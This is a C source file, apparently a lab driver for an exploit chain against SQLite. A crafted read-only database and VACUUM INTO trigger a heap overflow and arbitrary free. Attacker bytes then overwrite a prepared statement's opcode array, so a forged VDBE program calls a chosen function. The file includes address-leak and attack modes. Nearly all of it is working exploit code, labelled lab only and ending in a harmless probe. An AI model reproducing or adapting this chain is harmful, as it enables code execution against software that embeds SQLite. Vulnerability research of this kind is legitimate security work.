/*
 * sim_arb.c - arbwrite-xz lab driver (SQLite 3.54.0 vanilla, XZone arena model,
 * -DNDEBUG, Linux x86_64, lab only; no iPhone test, directive COM.md d367d03).
 *
 * Chain demonstrated under the XZone model:
 *   crafted READONLY db -> VACUUM main INTO -> trigger (type='index' smuggling)
 *   -> public 17ca6256 overflow (57 o) into the FTS5 `aColName` Mem array
 *   -> Mem.flags=MEM_Null, Mem.szMalloc!=0, Mem.zMalloc=victim, Mem.db=real db
 *   -> sqlite3DbNNFreeNN(db, victim) = free(victim) at FTS5 statement finalize
 *   -> an allocation made by SQL (`SELECT X'..' || ''` prepared BEFORE the VACUUM)
 *      reuses the freed block and writes attacker-chosen bytes into it.
 *
 * Victim = the Vdbe.aOp array (1000 o, class 1024) of a statement V prepared
 * before the VACUUM.  When the SQL string-concatenation result lands on that
 * block, V->aOp holds the forged VdbeOp program taken from the blob file and
 * sqlite3_step(V) executes it: Integer r1, r2, r3; Function p4=ctx; Halt,
 * where the forged sqlite3_context and FuncDef sit inside the same block
 * (addresses known: fixed XZone arena, -no-pie) and xSFunc = arb_probe().
 *
 * The whole SQLite amalgamation is included in this translation unit so the
 * driver can read Vdbe fields and build the forged bytes.
 *
 * modes:
 *   sim_arb leak   <crafted.db> <blobfile>
 *   sim_arb attack <crafted.db> <out.db> <blobfile>
 * Environment: ARB_NS = number of concat statements prepared before the VACUUM
 *              (default 1); they are stepped in order after the VACUUM until one
 *              of their result buffers equals V->aOp.
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <stddef.h>
#include <signal.h>
#include <ucontext.h>
#include <unistd.h>

#include "sqlite3_xz.c"

/* Lab only: print the faulting RIP so the crash site is identifiable. */
static void arb_segv(int sig, siginfo_t *si, void *uc){
  unsigned long rip = 0;
#if defined(__x86_64__)
  rip = (unsigned long)((ucontext_t *)uc)->uc_mcontext.gregs[REG_RIP];
#endif
  fprintf(stderr, "SIM_FAULT sig=%d addr=%p rip=0x%lx\n", sig, si ? si->si_addr : 0, rip);
  fflush(stderr);
  _exit(139);
}

char arb_fake_db[4096];   /* zeroed fake sqlite3 (usable when db is not needed) */

volatile int arb_probe_calls = 0;
volatile unsigned long long arb_arg0 = 0, arb_arg1 = 0, arb_arg2 = 0;
volatile void *arb_ctx = 0;

/* Target of the forged FuncDef.xSFunc: shape of a normal SQL function. */
static void arb_probe(sqlite3_context *ctx, int argc, sqlite3_value **argv){
  arb_probe_calls++;
  arb_ctx = (void *)ctx;
  if( argc > 0 && argv ) arb_arg0 = (unsigned long long)sqlite3_value_int64(argv[0]);
  if( argc > 1 && argv ) arb_arg1 = (unsigned long long)sqlite3_value_int64(argv[1]);
  if( argc > 2 && argv ) arb_arg2 = (unsigned long long)sqlite3_value_int64(argv[2]);
  fprintf(stderr, "NB_ARB_PROBE call=%d ctx=%p argc=%d a0=0x%llx a1=0x%llx a2=0x%llx\n",
          (int)arb_probe_calls, (void *)ctx, argc, arb_arg0, arb_arg1, arb_arg2);
  fflush(stderr);
}

static unsigned char *read_blob(const char *path, size_t *pn){
  FILE *f = fopen(path, "rb");
  long n;
  unsigned char *b;
  if( !f ){ fprintf(stderr, "cannot open %s\n", path); exit(2); }
  fseek(f, 0, SEEK_END); n = ftell(f); fseek(f, 0, SEEK_SET);
  if( n < 0 ){ fprintf(stderr, "bad size %s\n", path); exit(2); }
  b = (unsigned char *)malloc((size_t)n + 1);
  if( !b || fread(b, 1, (size_t)n, f) != (size_t)n ){
    fprintf(stderr, "read %s failed\n", path); exit(2);
  }
  fclose(f);
  *pn = (size_t)n;
  return b;
}

/* SQL that makes SQLite allocate len+2 bytes and fill them with the blob:
   OP_Blob (ephemeral pointer to the prepared literal) then OP_Concat with ''
   -> sqlite3VdbeMemGrow(pOut, nByte+2) = sqlite3DbMallocRawNN(db, len+2). */
static char *make_concat_sql(const unsigned char *b, size_t n){
  static const char hexd[] = "0123456789abcdef";
  char *s = (char *)malloc(2 * n + 32);
  size_t i, j = 0;
  memcpy(s, "SELECT X'", 9); j = 9;
  for(i = 0; i < n; i++){ s[j++] = hexd[b[i] >> 4]; s[j++] = hexd[b[i] & 15]; }
  memcpy(s + j, "' || ''", 8); j += 7;
  s[j] = 0;
  return s;
}

static Vdbe *prep(sqlite3 *db, const char *sql, sqlite3_stmt **out, const char *tag){
  int rc = sqlite3_prepare_v2(db, sql, -1, out, 0);
  if( rc != SQLITE_OK ){
    fprintf(stderr, "prepare %s rc=%d %s\n", tag, rc, sqlite3_errmsg(db));
    exit(2);
  }
  return (Vdbe *)(void *)(*out);
}

static sqlite3 *open_ro(const char *path){
  sqlite3 *db = 0;
  int rc = sqlite3_open_v2(path, &db, SQLITE_OPEN_READONLY, 0);
  if( rc != SQLITE_OK ){
    fprintf(stderr, "open(%s) rc=%d %s\n", path, rc, db ? sqlite3_errmsg(db) : "(null)");
    exit(2);
  }
  return db;
}

int main(int argc, char **argv){
  sqlite3 *db;       /* connection 1: the crafted READONLY db (VACUUM runs here) */
  sqlite3 *dbAux;    /* connection 2: clean in-memory db; holds V and S */
  sqlite3_stmt *stV = 0, *stS[64];
  Vdbe *pV, *pS[64];
  size_t n = 0;
  unsigned char *blob;
  char *sqlS;
  char sql[2048], *err = 0;
  int rc, ns = 1, i, match_at = -1;
  const char *e;
  const char *vsql = "SELECT 1,2,3,4,5,6";

  if( argc >= 2 && strcmp(argv[1], "xztest") == 0 ){
    /* Raw XZone-model semantics of free(): a live block goes back to its
       chunk's LIFO freelist (the next same-class allocation returns it); an
       already-freed block or an interior pointer -> "XZSIM: bad free" (the
       model prints and ignores it; a real allocator aborts/corrupts). */
    void *a, *b, *c;
    size_t rq = 0, blk = 0; int al = 0, known;
    a = nb_malloc(2400);
    known = nb_ptr_info(a, &rq, &blk, &al);
    printf("XZTEST alloc2400 ptr=%p known=%d req=%zu block=%zu alive=%d\n", a, known, rq, blk, al);
    nb_free(a);
    known = nb_ptr_info(a, &rq, &blk, &al);
    printf("XZTEST after_free known=%d alive=%d\n", known, al);
    b = nb_malloc(2400);
    printf("XZTEST realloc2400 ptr=%p same_after_free=%d\n", b, b == a);
    nb_free(b);
    nb_free(b);                 /* double free: bad free on stderr */
    c = nb_malloc(2400);
    printf("XZTEST alloc_after_double_free same=%d (freelist pushed once)\n", c == a);
    nb_free(c);
    nb_free((char *)a + 8);     /* interior pointer: bad free on stderr */
    printf("XZTEST done\n");
    return 0;
  }
  if( argc < 4 || (strcmp(argv[1], "leak") != 0 && strcmp(argv[1], "attack") != 0) ){
    fprintf(stderr, "usage: %s leak <db> <blobfile> | attack <db> <out.db> <blobfile> | xztest\n", argv[0]);
    return 1;
  }
  e = getenv("ARB_NS");
  if( e && e[0] ) ns = atoi(e);
  if( ns < 1 ) ns = 1;
  if( ns > 64 ) ns = 64;
  e = getenv("ARB_VSQL");
  if( e && e[0] ) vsql = e;
  {
    struct sigaction sa;
    memset(&sa, 0, sizeof(sa));
    sa.sa_sigaction = arb_segv;
    sa.sa_flags = SA_SIGINFO;
    sigaction(SIGSEGV, &sa, 0);
    sigaction(SIGBUS, &sa, 0);
    sigaction(SIGABRT, &sa, 0);
    sigaction(SIGILL, &sa, 0);
    sigaction(SIGFPE, &sa, 0);
  }

  blob = read_blob(argv[argc - 1], &n);
  sqlS = make_concat_sql(blob, n);
  db = open_ro(argv[2]);
  rc = sqlite3_open_v2(":memory:", &dbAux, SQLITE_OPEN_READWRITE | SQLITE_OPEN_CREATE, 0);
  if( rc != SQLITE_OK ){ fprintf(stderr, "open aux rc=%d\n", rc); return 2; }
  /* The crafted schema only loads under VACUUM (SQLITE_WriteSchema), so every
     statement we prepare is prepared on the clean connection dbAux.  All
     allocations share the same process-wide XZone model. */
  pV = prep(dbAux, vsql, &stV, "V");
  for(i = 0; i < ns; i++){
    char tag[32];
    snprintf(tag, sizeof(tag), "S%d", i);
    pS[i] = prep(dbAux, sqlS, &stS[i], tag);
  }

  if( strcmp(argv[1], "leak") == 0 ){
    size_t rq = 0, blk = 0; int al = 0, known = nb_ptr_info((void *)pV->aOp, &rq, &blk, &al);
    printf("AOPINFO known_in_xzone=%d req=%zu block=%zu alive=%d lookaside_sz=%d\n", known, rq, blk, al, (int)dbAux->lookaside.sz);
    printf("LEAK db=0x%llx db_aux=0x%llx fake_db=0x%llx probe=0x%llx v_aop=0x%llx v_nop=%d v_nopalloc=%d v_nmem=%d s0_aop=0x%llx s0_nop=%d s0_nopalloc=%d blob_n=%zu ns=%d\n",
           (unsigned long long)(uintptr_t)db, (unsigned long long)(uintptr_t)dbAux,
           (unsigned long long)(uintptr_t)arb_fake_db,
           (unsigned long long)(uintptr_t)arb_probe,
           (unsigned long long)(uintptr_t)pV->aOp, (int)pV->nOp, (int)pV->nOpAlloc, (int)pV->nMem,
           (unsigned long long)(uintptr_t)pS[0]->aOp, (int)pS[0]->nOp, (int)pS[0]->nOpAlloc, n, ns);
    sqlite3_finalize(stV);
    for(i = 0; i < ns; i++) sqlite3_finalize(stS[i]);
    sqlite3_close(dbAux);
    sqlite3_close(db);
    return 0;
  }

  printf("ATK db=0x%llx db_aux=0x%llx v_aop=0x%llx v_nop=%d v_nopalloc=%d v_nmem=%d s0_aop=0x%llx s0_nop=%d ns=%d\n",
         (unsigned long long)(uintptr_t)db, (unsigned long long)(uintptr_t)dbAux,
         (unsigned long long)(uintptr_t)pV->aOp, (int)pV->nOp, (int)pV->nOpAlloc, (int)pV->nMem,
         (unsigned long long)(uintptr_t)pS[0]->aOp, (int)pS[0]->nOp, ns);
  snprintf(sql, sizeof(sql), "VACUUM main INTO '%s'", argv[3]);
  remove(argv[3]);
  rc = sqlite3_exec(db, sql, 0, 0, &err);
  printf("VACUUM rc=%d extended=%d err=%s\n", rc, sqlite3_extended_errcode(db), err ? err : "(none)");
  fflush(stdout);
  sqlite3_free(err);

  for(i = 0; i < ns; i++){
    const void *buf;
    int blen;
    rc = sqlite3_step(stS[i]);
    buf = sqlite3_column_blob(stS[i], 0);
    blen = sqlite3_column_bytes(stS[i], 0);
    printf("STEP_S i=%d rc=%d buf=%p len=%d match_v_aop=%d\n", i, rc, buf, blen, buf == (void *)pV->aOp);
    if( buf == (void *)pV->aOp && match_at < 0 ) match_at = i;
    fflush(stdout);
    if( match_at >= 0 ) break;
  }
  if( match_at >= 0 ){
    printf("AOP_HEAD %02x %02x %02x %02x %02x %02x %02x %02x\n",
           ((unsigned char *)pV->aOp)[0], ((unsigned char *)pV->aOp)[1], ((unsigned char *)pV->aOp)[2],
           ((unsigned char *)pV->aOp)[3], ((unsigned char *)pV->aOp)[4], ((unsigned char *)pV->aOp)[5],
           ((unsigned char *)pV->aOp)[6], ((unsigned char *)pV->aOp)[7]);
  }
  fflush(stdout);
  rc = sqlite3_step(stV);
  printf("STEP_V rc=%d col0=%lld probe_calls=%d a0=0x%llx a1=0x%llx a2=0x%llx ctx=%p match_at=%d\n",
         rc, (rc == SQLITE_ROW ? (long long)sqlite3_column_int64(stV, 0) : -1LL),
         (int)arb_probe_calls, arb_arg0, arb_arg1, arb_arg2, (void *)arb_ctx, match_at);
  if( match_at >= 0 ){
    /* Lab cleanup only: the block now belongs to S's result buffer, so detach
       it from V's Vdbe (in a real chain the process would not finalize V). */
    pV->aOp = 0;
    pV->nOp = 0;
    pV->nOpAlloc = 0;
  }
  for(i = 0; i < ns; i++){ sqlite3_reset(stS[i]); sqlite3_finalize(stS[i]); }
  sqlite3_reset(stV); sqlite3_finalize(stV);
  printf("ARB_END probe_calls=%d match_at=%d\n", (int)arb_probe_calls, match_at);
  sqlite3_close(dbAux);
  sqlite3_close(db);
  return 0;
}
